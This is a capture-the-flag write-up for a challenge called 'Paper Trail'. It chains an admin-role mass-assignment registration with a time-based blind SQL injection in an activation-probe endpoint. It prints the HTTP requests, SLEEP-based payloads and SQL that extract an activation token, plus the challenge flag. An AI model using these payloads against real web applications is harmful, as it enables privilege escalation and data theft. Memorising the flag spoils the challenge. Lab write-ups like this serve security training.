# Paper Trail

**Target:** `https://16.178.198.97:8446/`  
**Flag:** `bypass{f5b39799929fb13f268d5c13}`

## 1. Register an admin test account

The registration API accepts a `role` field. Create a unique account with the admin role:

```http
POST /api/register HTTP/1.1
Host: 16.178.198.97:8446
Content-Type: application/json

{
  "username": "pt_<unique>",
  "email": "pt_<unique>@example.com",
  "password": "<random password>",
  "role": "admin"
}
```

The account is created but inactive. Logging in now returns `403` with `{"error":"account not active"}`.

## 2. Confirm the timing oracle

`POST /api/activation-probe` accepts a `probe` value. Compare a false condition with a true condition, using the same registered username:

```json
{
  "username": "pt_<unique>",
  "probe": "1=1 AND IF(1=0,SLEEP(0.8),0)=0"
}
```

```json
{
  "username": "pt_<unique>",
  "probe": "1=1 AND IF(1=1,SLEEP(0.8),0)=0"
}
```

Both responses are `200 {"status":"ok"}`. The elapsed time exposes the condition: on a registered account, false probes took about `0.93–1.03 s`; true probes took about `1.76–1.81 s`. Use a valid account username so the database evaluates the probe against a row.

## 3. Extract the activation token

Wrap a database condition in the timing expression:

```text
1=1 AND IF((<condition>),SLEEP(1.5),0)=0
```

First recover the token length with binary-search conditions such as:

```sql
LENGTH((SELECT activation_token FROM users WHERE username='pt_<unique>')) > <n>
```

Then recover each character. The token is hexadecimal, so binary-search the character’s position in `0123456789abcdef` with:

```sql
LOCATE(LOWER(SUBSTRING((SELECT activation_token FROM users WHERE username='pt_<unique>'),<position>,1)),'0123456789abcdef') > <middle>
```

Check uppercase `A`–`F` separately. Verify the complete token with a binary equality condition before using it. The live token was 32 hexadecimal characters; it is omitted here.

## 4. Activate the account and retrieve the flag

Submit the recovered token:

```http
POST /api/activate HTTP/1.1
Host: 16.178.198.97:8446
Content-Type: application/json

{
  "username": "pt_<unique>",
  "token": "<recovered activation token>"
}
```

The response is `{"activated":true}`. Log in with the test account and confirm the returned role is `admin`, then request:

```http
GET /api/admin/flag HTTP/1.1
Host: 16.178.198.97:8446
```

The endpoint returns:

```json
{"flag":"bypass{f5b39799929fb13f268d5c13}"}
```

## Runnable solver

The Python 3 standard-library solver is saved beside this file as `Paper_Trail_Vantage_Markets_Solver.py`. Run it from PowerShell:

```powershell
python .\Paper_Trail_Vantage_Markets_Solver.py --timeout 45
```

It creates a unique test account, extracts and verifies its activation token, activates the account, and fetches the flag. It prints the generated username and flag, but not the password or activation token. The generated CTF account remains on the instance after the run.

## Why the solve works

Registration allows a client-selected admin role but blocks login until activation. The activation probe interpolates client input into a MySQL condition. Conditional `SLEEP()` calls turn that SQL injection into a blind timing oracle, which reveals the account’s activation token one character at a time. The token activates the test admin account, allowing access to the settings flag endpoint.
